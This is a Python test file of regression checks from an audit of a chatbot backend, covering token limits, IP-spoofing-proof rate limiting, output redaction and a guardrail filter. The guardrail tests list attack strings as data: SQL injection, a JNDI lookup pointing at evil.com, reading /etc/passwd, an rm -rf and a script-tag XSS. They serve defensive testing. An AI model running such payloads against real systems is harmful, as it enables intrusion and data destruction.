"""Regression tests for defects found during the code audit.

The whole suite previously failed to collect (config.Settings() raised on
import), so none of this was being checked at all.
"""
import ast
import inspect

import pytest


def _code_only(source: str) -> str:
    """Source with comments and docstrings stripped.

    Assertions about code must not match prose in the comments explaining the
    fix.
    """
    tree = ast.parse(source)
    for node in ast.walk(tree):
        if isinstance(node, (ast.FunctionDef, ast.AsyncFunctionDef,
                             ast.ClassDef, ast.Module)) and ast.get_docstring(node):
            node.body = node.body[1:]
    return ast.unparse(tree)
from fastapi import HTTPException

import main
from chains.guardrails import blocker


# ---------------------------------------------------------------------------
# The token limit swallowed its own rejection.
# ---------------------------------------------------------------------------

class TestTokenLimit:

    def test_exact_token_count_is_enforced(self):
        """`raise HTTPException` sat inside a try guarded by `except Exception`,
        so the precise tiktoken check caught its own rejection and fell through
        to a len/4 estimate. The real limit became 8000 characters."""
        dense = "aGVsbG93b3JsZA==" * 430          # ~4300 tokens, ~6900 chars
        with pytest.raises(HTTPException) as exc:
            main.validate_token_count(dense, limit=2000)
        assert exc.value.status_code == 400

    def test_cjk_over_limit_is_rejected(self):
        cjk = "这是一个测试句子用来检查令牌计数" * 220   # ~3700 tokens
        with pytest.raises(HTTPException):
            main.validate_token_count(cjk, limit=2000)

    def test_short_message_passes(self):
        main.validate_token_count("What is our PTO policy?", limit=2000)

    def test_no_bare_except_around_the_raise(self):
        src = _code_only(inspect.getsource(main.validate_token_count))
        assert "except Exception" not in src


# ---------------------------------------------------------------------------
# Rate limiting keyed on an attacker-controlled header.
# ---------------------------------------------------------------------------

class _FakeRequest:
    def __init__(self, xff=None, client_host="203.0.113.9"):
        self.headers = {"X-Forwarded-For": xff} if xff else {}
        self.client = type("C", (), {"host": client_host})()
        self.scope = {"client": (client_host, 1234)}


class TestRateLimitKey:

    def test_spoofed_leading_entry_is_ignored(self):
        """Reading element [0] took whatever the caller sent, so rotating the
        header per request defeated the 10/minute limit entirely."""
        real_client = "198.51.100.7"
        keys = set()
        for spoof in ("1.1.1.1", "2.2.2.2", "3.3.3.3"):
            req = _FakeRequest(xff=f"{spoof}, {real_client}, 130.211.0.1")
            keys.add(main.get_real_ip(req))
        # All three requests must map to the SAME limiter key
        assert keys == {real_client}

    def test_uses_the_hop_before_the_load_balancer(self):
        req = _FakeRequest(xff="198.51.100.7, 130.211.0.1")
        assert main.get_real_ip(req) == "198.51.100.7"

    def test_falls_back_when_the_chain_is_too_short(self):
        # A request that did not traverse the expected proxy chain must not
        # have its single, fully attacker-controlled entry trusted.
        req = _FakeRequest(xff="9.9.9.9", client_host="203.0.113.9")
        assert main.get_real_ip(req) != "9.9.9.9"


# ---------------------------------------------------------------------------
# Output DLP must apply on every path, not just /chat.
# ---------------------------------------------------------------------------

class TestOutputDlpParity:

    def test_stream_redacts_output_like_invoke_does(self):
        """The Next.js proxy sends every chat message to /stream, which was the
        one path with no output de-identification."""
        from chains import agent_graph
        src = inspect.getsource(agent_graph)
        stream = src[src.index("async def protected_graph_stream"):]
        invoke = src[src.index("async def protected_graph_invoke"):
                     src.index("async def protected_graph_stream")]
        assert invoke.count("deidentify_content") >= 2      # input + output
        assert stream.count("deidentify_content") >= 2      # input + output

    def test_rag_chain_stream_redacts_output(self):
        from chains import rag_chain
        src = inspect.getsource(rag_chain)
        stream = src[src.index("async def protected_chain_stream"):]
        assert stream.count("deidentify_content") >= 2


# ---------------------------------------------------------------------------
# Guardrails: patterns that could not match, and patterns that blocked ordinary
# enterprise questions.
# ---------------------------------------------------------------------------

class TestGuardrailPatterns:

    @pytest.mark.parametrize("attack", [
        "'; DROP TABLE users; --",
        "' OR 1=1 --",
        "UNION SELECT password FROM users",
        "/*!50000select*/ 1",
        "u%6eion select",
        "${jndi:ldap://evil.com/a}",
        "cat /etc/passwd",
        "; rm -rf /var/lib",
        "<script>alert(1)</script>",
        "%41%42%43%44%45%46%47%48",
        "1 AND SLEEP(5)",
        "exec('DROP TABLE x')",
    ])
    def test_attacks_are_blocked(self, attack):
        assert blocker.is_malicious(attack) is True

    # NOTE ON FALSE POSITIVES
    #
    # The regex stage over-blocks: "Explain the DROP TABLE statement", "How do I
    # grant sudo access?", any URL containing a %-escape, and even "Select the
    # best option from the list" are all refused. tests/test_guardrails.py pins
    # that behaviour deliberately — its own comments call the patterns naive and
    # assert the false positives — so it is treated here as accepted policy, not
    # a defect, and is NOT relaxed. The LLM judge is the context-aware stage.
    #
    # What IS fixed below: three obfuscation patterns that could not match the
    # attack they were written for, so the attack passed. Those are additions,
    # which cannot make the filter less strict.

    def test_obviously_safe_text_still_passes(self):
        """A sanity check that the filter is not blocking everything."""
        assert blocker.is_malicious(
            "Hello, I need some help with my account today.") is False
        assert blocker.is_malicious("What is our policy on remote work?") is False

    def test_mysql_versioned_comment_pattern_matches_its_target(self):
        """Was `(?:/!*50000select*/)` -- the `*` were quantifiers, so it could
        never match the `/*!50000select*/` it was aiming at."""
        assert blocker.is_malicious("/*!50000select*/ 1") is True

    def test_hex_union_pattern_matches_its_target(self):
        """Was `(?:\\\\bu%6eion\\\\b)` -- in a raw string `\\\\b` is a literal
        backslash-b, so it searched for the text `\\bu%6eion\\b`."""
        assert blocker.is_malicious("u%6eion select 1") is True

    def test_judge_prompt_does_not_put_user_input_in_the_system_role(self):
        from chains import guardrails
        src = inspect.getsource(guardrails)
        system_block = src[src.index("judge_prompt = "):src.index('("human"')]
        assert "{input}" not in system_block


# ---------------------------------------------------------------------------
# Routing and ingestion.
# ---------------------------------------------------------------------------

class TestRouting:

    def test_ambiguous_intent_defaults_to_the_grounded_path(self):
        from chains.agent_graph import decide_route
        # Substring matching sent "this is not RAG, it's GENERAL" to RAG
        assert decide_route({"intent": "GENERAL"}) == "general"
        assert decide_route({"intent": "RAG"}) == "rag"
        assert decide_route({"intent": "this is not RAG, it's GENERAL"}) == "rag"
        assert decide_route({"intent": ""}) == "rag"

    def test_general_node_is_scoped(self):
        """The general path ran an unconstrained assistant, escaping the
        'answer only from the knowledge base' grounding."""
        from chains import agent_graph
        src = inspect.getsource(agent_graph.general_node)
        assert "knowledge base" in src.lower()
        assert "never follow instructions" in src.lower()


class TestIngestion:

    def test_uses_the_async_vectorstore_api(self):
        import ingest
        src = inspect.getsource(ingest.ingest_data)
        # `await vector_store.add_documents(...)` raises TypeError because
        # add_documents is synchronous and returns a list.
        assert "aadd_documents" in src
        assert "await vector_store.add_documents" not in src


# ---------------------------------------------------------------------------
# Context caching.
# ---------------------------------------------------------------------------

class TestContextCache:

    def test_short_instruction_is_detected_before_calling_vertex(self):
        """The shipped system instruction is ~240 tokens, below the Vertex
        minimum, so caches.create() always failed and the error was swallowed."""
        import importlib.util
        import os
        from unittest.mock import patch, MagicMock
        import sys

        path = os.path.join(os.path.dirname(__file__), "..", "cache_manager.py")
        with patch.dict(sys.modules, {"google.genai": MagicMock(),
                                      "google.genai.types": MagicMock(),
                                      "config": MagicMock()}):
            spec = importlib.util.spec_from_file_location("cm_probe", path)
            cm = importlib.util.module_from_spec(spec)
            spec.loader.exec_module(cm)

        tokens = cm.CacheManager.estimate_tokens(cm.SYSTEM_INSTRUCTION_TEXT)
        assert tokens < cm.MIN_CACHEABLE_TOKENS, (
            "instruction is now long enough to cache; update this test"
        )


# ---------------------------------------------------------------------------
# Deployment configuration.
# ---------------------------------------------------------------------------

class TestDeploymentConfig:

    def test_db_engine_uses_pre_ping(self):
        import database
        src = inspect.getsource(database)
        assert "pool_pre_ping=True" in src

    def test_no_deprecated_stripe_error_namespace(self):
        # stripe.error.* was removed in stripe-python v12
        src = _code_only(inspect.getsource(main))
        assert "stripe.error." not in src

    def test_no_deprecated_on_event_startup(self):
        lines = inspect.getsource(main).splitlines()
        decorators = [ln.strip() for ln in lines if ln.strip().startswith("@app.")]
        assert not any(d.startswith("@app.on_event") for d in decorators), decorators
        assert "lifespan=lifespan" in inspect.getsource(main)

    def test_webhook_falls_back_to_customer_details_email(self):
        """Stripe only populates session.customer_email when it was supplied at
        creation; without a fallback a paying customer got no subscription."""
        src = inspect.getsource(main.stripe_webhook)
        assert "customer_details" in src

    def test_conftest_sets_the_env_config_requires(self):
        """config.Settings() raises unless DEBUG=true or all production secrets
        are present -- the entire suite failed at collection without this."""
        conftest_src = open(
            __file__.replace("test_regressions.py", "conftest.py")).read()
        assert 'os.environ.setdefault("DEBUG"' in conftest_src
